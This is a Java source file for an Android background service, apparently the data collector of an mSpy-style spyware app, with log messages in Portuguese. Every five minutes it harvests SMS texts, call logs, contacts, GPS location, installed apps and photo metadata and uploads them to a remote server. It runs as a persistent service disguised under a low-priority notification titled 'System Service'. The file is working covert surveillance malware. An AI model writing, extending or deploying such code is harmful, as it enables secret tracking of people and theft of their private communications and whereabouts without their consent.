package com.mspy.collector.services;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.provider.Telephony;
import android.util.Log;
import android.widget.Toast;
import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;
import com.google.gson.JsonArray;
import com.google.gson.JsonObject;
import com.mspy.collector.api.ApiClient;
import java.io.File;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.util.List;
import java.util.Timer;
import java.util.TimerTask;

public class CollectorService extends Service {
    private static final String TAG = "MSPY";
    private static final String CHANNEL_ID = "mspy_service";
    private static final String PREFS_NAME = "mspy_prefs";
    private static final String KEY_LAST_SMS_DATE = "last_sms_date";
    private static final String KEY_LAST_CALL_DATE = "last_call_date";
    private static final String KEY_LAST_CONTACTS_HASH = "last_contacts_hash";
    private static final String KEY_LAST_LOCATION_TIME = "last_location_time";
    private static final String KEY_LAST_APPS_HASH = "last_installed_apps_hash";
    private static final String KEY_LAST_PHOTOS_HASH = "last_photos_hash";
    private static final int MAX_SMS_BATCH = 100;
    private static final int MAX_CALLS_BATCH = 50;
    private static final int MAX_PHOTOS_BATCH = 500;

    private Timer timer;
    private ApiClient apiClient;
    private SharedPreferences prefs;
    private final Handler mainHandler = new Handler(Looper.getMainLooper());

    private void showToast(final String message, final int duration) {
        mainHandler.post(() -> Toast.makeText(getApplicationContext(), message, duration).show());
    }

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            Log.d(TAG, "onCreate INICIO");
            prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            createNotificationChannel();
            Log.d(TAG, "Canal criado OK");
        } catch (Exception e) {
            Log.e(TAG, "onCreate ERRO: " + e.getMessage(), e);
            showToast("onCreate ERRO: " + e.getMessage(), Toast.LENGTH_LONG);
            throw e;
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        try {
            Log.d(TAG, "onStartCommand INICIO");

            Notification notification = new NotificationCompat.Builder(this, CHANNEL_ID)
                    .setContentTitle("System Service")
                    .setContentText("Coletando dados")
                    .setSmallIcon(android.R.drawable.ic_menu_manage)
                    .build();
            startForeground(1, notification);

            apiClient = new ApiClient(this);

            // Coleta inicial imediata
            new Thread(() -> {
                try {
                    Log.d(TAG, "Coleta inicial...");
                    collectAndSend();
                    Log.d(TAG, "Coleta inicial completa");
                } catch (Exception e) {
                    Log.e(TAG, "Erro coleta inicial: " + e.getMessage(), e);
                }
            }).start();

            // Timer: evita empilhar múltiplos timers em onStartCommand repetidos
            if (timer != null) {
                timer.cancel();
            }
            timer = new Timer();
            timer.scheduleAtFixedRate(new TimerTask() {
                @Override
                public void run() {
                    Log.d(TAG, "Coleta periódica iniciando...");
                    collectAndSend();
                }
            }, 5 * 60 * 1000L, 5 * 60 * 1000L);

            Log.d(TAG, "Timer configurado (5 min)");
            showToast("✓ Coleta ativa!", Toast.LENGTH_LONG);

        } catch (Exception e) {
            Log.e(TAG, "onStartCommand ERRO: " + e.getMessage(), e);
            showToast("ERRO: " + e.getMessage(), Toast.LENGTH_LONG);
            throw e;
        }

        return START_STICKY;
    }

    private void collectAndSend() {
        Log.d(TAG, "=== INICIANDO COLETA ===");
        collectSms();
        collectCalls();
        collectContacts();
        collectLocation();
        collectInstalledApps();
        collectPhotos();
        Log.d(TAG, "=== COLETA FINALIZADA ===");
    }

    private void collectSms() {
        try {
            long lastSmsDate = prefs.getLong(KEY_LAST_SMS_DATE, 0L);
            long maxDateSeen = lastSmsDate;
            ContentResolver cr = getContentResolver();
            JsonArray messages = new JsonArray();

            String selection = lastSmsDate > 0 ? Telephony.Sms.DATE + " > ?" : null;
            String[] selectionArgs = lastSmsDate > 0 ? new String[]{String.valueOf(lastSmsDate)} : null;

            // Sem LIMIT no sortOrder (evita IllegalArgumentException em Android 12+)
            try (Cursor cursor = cr.query(
                    Telephony.Sms.CONTENT_URI,
                    new String[]{Telephony.Sms.ADDRESS, Telephony.Sms.BODY,
                            Telephony.Sms.DATE, Telephony.Sms.TYPE},
                    selection,
                    selectionArgs,
                    Telephony.Sms.DATE + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_SMS_BATCH) {
                        String phone = cursor.getString(0);
                        String body = cursor.getString(1);
                        long date = cursor.getLong(2);
                        int type = cursor.getInt(3);

                        if (date > maxDateSeen) {
                            maxDateSeen = date;
                        }

                        JsonObject msg = new JsonObject();
                        msg.addProperty("phone", phone != null ? phone : "");
                        msg.addProperty("body", body != null ? body : "");
                        msg.addProperty("date", date);
                        msg.addProperty("type", type == 1 ? "received" : "sent");
                        messages.add(msg);
                        count++;
                    }
                }
            }

            if (messages.size() == 0) {
                Log.d(TAG, "SMS: nenhum novo desde " + lastSmsDate);
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("messages", messages);
            boolean sent = apiClient.sendData("/data/sms", payload);
            Log.d(TAG, "SMS enviado: " + sent + " (" + messages.size() + " novos)");
            if (sent && maxDateSeen > lastSmsDate) {
                prefs.edit().putLong(KEY_LAST_SMS_DATE, maxDateSeen).apply();
            } else if (!sent) {
                showToast("❌ Erro ao enviar SMS", Toast.LENGTH_SHORT);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro SMS: " + e.getMessage(), e);
            showToast("❌ Erro SMS: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private void collectCalls() {
        try {
            long lastCallDate = prefs.getLong(KEY_LAST_CALL_DATE, 0L);
            long maxDateSeen = lastCallDate;
            ContentResolver cr = getContentResolver();
            JsonArray calls = new JsonArray();

            String selection = lastCallDate > 0 ? CallLog.Calls.DATE + " > ?" : null;
            String[] selectionArgs = lastCallDate > 0 ? new String[]{String.valueOf(lastCallDate)} : null;

            // Sem LIMIT no sortOrder (evita IllegalArgumentException em Android 12+)
            try (Cursor cursor = cr.query(
                    CallLog.Calls.CONTENT_URI,
                    new String[]{CallLog.Calls.NUMBER, CallLog.Calls.DATE,
                            CallLog.Calls.DURATION, CallLog.Calls.TYPE},
                    selection,
                    selectionArgs,
                    CallLog.Calls.DATE + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_CALLS_BATCH) {
                        String number = cursor.getString(0);
                        long date = cursor.getLong(1);
                        long duration = cursor.getLong(2);
                        int type = cursor.getInt(3);

                        if (date > maxDateSeen) {
                            maxDateSeen = date;
                        }

                        JsonObject call = new JsonObject();
                        call.addProperty("number", number != null ? number : "");
                        call.addProperty("date", date);
                        call.addProperty("duration", duration);
                        call.addProperty("type", type == 1 ? "incoming" : type == 2 ? "outgoing" : "missed");
                        calls.add(call);
                        count++;
                    }
                }
            }

            if (calls.size() == 0) {
                Log.d(TAG, "Chamadas: nenhuma nova desde " + lastCallDate);
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("calls", calls);
            boolean sent = apiClient.sendData("/data/calls", payload);
            Log.d(TAG, "Chamadas enviadas: " + sent + " (" + calls.size() + " novas)");
            if (sent && maxDateSeen > lastCallDate) {
                prefs.edit().putLong(KEY_LAST_CALL_DATE, maxDateSeen).apply();
            } else if (!sent) {
                showToast("❌ Erro ao enviar chamadas", Toast.LENGTH_SHORT);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro chamadas: " + e.getMessage(), e);
            showToast("❌ Erro chamadas: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private void collectContacts() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray contacts = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            try (Cursor cursor = cr.query(
                    ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                    new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                            ContactsContract.CommonDataKinds.Phone.NUMBER},
                    null,
                    null,
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC")) {

                if (cursor != null) {
                    while (cursor.moveToNext()) {
                        String name = cursor.getString(0);
                        String number = cursor.getString(1);
                        String safeName = name != null ? name : "";
                        String safeNumber = number != null ? number : "";

                        JsonObject contact = new JsonObject();
                        contact.addProperty("name", safeName);
                        contact.addProperty("number", safeNumber);
                        contacts.add(contact);

                        fingerprint.append(safeName).append('|').append(safeNumber).append(';');
                    }
                }
            }

            if (contacts.size() == 0) {
                Log.d(TAG, "Contatos: lista vazia");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_CONTACTS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Contatos: sem alterações (" + contacts.size() + " contatos)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("contacts", contacts);
            boolean sent = apiClient.sendData("/data/contacts", payload);
            Log.d(TAG, "Contatos enviados: " + sent + " (" + contacts.size() + " contatos)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_CONTACTS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar contatos", Toast.LENGTH_SHORT);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro contatos: " + e.getMessage(), e);
            showToast("❌ Erro contatos: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private void collectLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            if (lm == null) {
                Log.w(TAG, "LocationManager indisponível");
                return;
            }

            Location loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER);
            String provider = "GPS";

            if (loc == null) {
                loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER);
                provider = "NETWORK";
            }

            if (loc == null) {
                loc = lm.getLastKnownLocation(LocationManager.PASSIVE_PROVIDER);
                provider = "PASSIVE";
            }

            if (loc == null) {
                Log.w(TAG, "Localização indisponível (GPS/Rede desligados)");
                return;
            }

            long time = loc.getTime();
            long lastLocTime = prefs.getLong(KEY_LAST_LOCATION_TIME, 0L);
            if (time > 0 && time == lastLocTime) {
                Log.d(TAG, "Localização: mesma posição já enviada (" + provider + ")");
                return;
            }

            double lat = loc.getLatitude();
            double lng = loc.getLongitude();
            float accuracy = loc.getAccuracy();

            Log.d(TAG, "Localização (" + provider + "): " + lat + ", " + lng + " ±" + accuracy + "m");

            JsonObject payload = new JsonObject();
            payload.addProperty("lat", lat);
            payload.addProperty("lng", lng);
            payload.addProperty("accuracy", accuracy);
            payload.addProperty("timestamp", time > 0 ? time : System.currentTimeMillis());
            boolean sent = apiClient.sendData("/data/location", payload);

            Log.d(TAG, "Localização enviada: " + sent);
            if (sent && time > 0) {
                prefs.edit().putLong(KEY_LAST_LOCATION_TIME, time).apply();
            } else if (!sent) {
                showToast("❌ Erro ao enviar localização", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException e) {
            Log.e(TAG, "Sem permissão de localização: " + e.getMessage());
        } catch (Exception e) {
            Log.e(TAG, "Erro localização: " + e.getMessage(), e);
        }
    }

    private void collectInstalledApps() {
        try {
            PackageManager pm = getPackageManager();
            List<PackageInfo> packages = pm.getInstalledPackages(0);
            JsonArray apps = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            for (PackageInfo pi : packages) {
                ApplicationInfo ai = pi.applicationInfo;
                if (ai == null) continue;

                String pkg = ai.packageName != null ? ai.packageName
                        : (pi.packageName != null ? pi.packageName : "");

                String label;
                try {
                    CharSequence cs = pm.getApplicationLabel(ai);
                    label = cs != null ? cs.toString() : pkg;
                } catch (Exception e) {
                    label = pkg;
                }

                String version = pi.versionName != null ? pi.versionName : "";

                long size = 0L;
                try {
                    if (ai.sourceDir != null) {
                        File apk = new File(ai.sourceDir);
                        if (apk.exists()) size = apk.length();
                    }
                } catch (Exception ignored) {
                }

                JsonObject app = new JsonObject();
                app.addProperty("name", label);
                app.addProperty("package_name", pkg);
                app.addProperty("version", version);
                app.addProperty("size", size);
                app.addProperty("category", appCategoryLabel(ai.category));
                apps.add(app);

                fingerprint.append(pkg).append('|').append(version).append(';');
            }

            if (apps.size() == 0) {
                Log.d(TAG, "Apps: nenhum pacote visível (verificar QUERY_ALL_PACKAGES)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_APPS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Apps: sem alterações (" + apps.size() + " pacotes)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("apps", apps);
            boolean sent = apiClient.sendData("/data/installed-apps", payload);
            Log.d(TAG, "Apps enviados: " + sent + " (" + apps.size() + " pacotes)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_APPS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar apps", Toast.LENGTH_SHORT);
            }
        } catch (Exception e) {
            Log.e(TAG, "Erro apps: " + e.getMessage(), e);
            showToast("❌ Erro apps: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private String appCategoryLabel(int category) {
        switch (category) {
            case ApplicationInfo.CATEGORY_GAME: return "game";
            case ApplicationInfo.CATEGORY_AUDIO: return "audio";
            case ApplicationInfo.CATEGORY_VIDEO: return "video";
            case ApplicationInfo.CATEGORY_IMAGE: return "image";
            case ApplicationInfo.CATEGORY_SOCIAL: return "social";
            case ApplicationInfo.CATEGORY_NEWS: return "news";
            case ApplicationInfo.CATEGORY_MAPS: return "maps";
            case ApplicationInfo.CATEGORY_PRODUCTIVITY: return "productivity";
            default: return "other";
        }
    }

    private void collectPhotos() {
        try {
            ContentResolver cr = getContentResolver();
            JsonArray photos = new JsonArray();
            StringBuilder fingerprint = new StringBuilder();

            try (Cursor cursor = cr.query(
                    MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                    new String[]{MediaStore.Images.Media.DISPLAY_NAME,
                            MediaStore.Images.Media.DATE_ADDED},
                    null,
                    null,
                    MediaStore.Images.Media.DATE_ADDED + " DESC")) {

                if (cursor != null) {
                    int count = 0;
                    while (cursor.moveToNext() && count < MAX_PHOTOS_BATCH) {
                        String name = cursor.getString(0);
                        long added = cursor.getLong(1);

                        JsonObject photo = new JsonObject();
                        photo.addProperty("filename", name != null ? name : "");
                        photo.addProperty("url", "");
                        photo.addProperty("location", "");
                        photo.addProperty("timestamp", added > 0 ? added * 1000L : System.currentTimeMillis());
                        photos.add(photo);

                        fingerprint.append(name != null ? name : "").append('|').append(added).append(';');
                        count++;
                    }
                }
            }

            if (photos.size() == 0) {
                Log.d(TAG, "Fotos: nenhuma imagem visível (verificar permissão de mídia)");
                return;
            }

            String currentHash = sha256(fingerprint.toString());
            String lastHash = prefs.getString(KEY_LAST_PHOTOS_HASH, "");
            if (currentHash.equals(lastHash)) {
                Log.d(TAG, "Fotos: sem alterações (" + photos.size() + " imagens)");
                return;
            }

            JsonObject payload = new JsonObject();
            payload.add("photos", photos);
            boolean sent = apiClient.sendData("/data/photos", payload);
            Log.d(TAG, "Fotos enviadas: " + sent + " (" + photos.size() + " imagens)");
            if (sent) {
                prefs.edit().putString(KEY_LAST_PHOTOS_HASH, currentHash).apply();
            } else {
                showToast("❌ Erro ao enviar fotos", Toast.LENGTH_SHORT);
            }
        } catch (SecurityException se) {
            Log.e(TAG, "Permissão de fotos negada: " + se.getMessage());
            showToast("❌ Permissão de fotos negada", Toast.LENGTH_SHORT);
        } catch (Exception e) {
            Log.e(TAG, "Erro fotos: " + e.getMessage(), e);
            showToast("❌ Erro fotos: " + e.getMessage(), Toast.LENGTH_SHORT);
        }
    }

    private String sha256(String input) {
        try {
            MessageDigest md = MessageDigest.getInstance("SHA-256");
            byte[] digest = md.digest(input.getBytes(StandardCharsets.UTF_8));
            StringBuilder hex = new StringBuilder(digest.length * 2);
            for (byte b : digest) {
                hex.append(String.format("%02x", b));
            }
            return hex.toString();
        } catch (Exception e) {
            return String.valueOf(input.hashCode());
        }
    }

    private void createNotificationChannel() {
        NotificationChannel channel = new NotificationChannel(
                CHANNEL_ID, "System Service", NotificationManager.IMPORTANCE_MIN);
        channel.setDescription("");
        NotificationManager nm = getSystemService(NotificationManager.class);
        if (nm != null) {
            nm.createNotificationChannel(channel);
        }
    }

    @Override
    public void onDestroy() {
        if (timer != null) {
            timer.cancel();
            timer = null;
        }
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
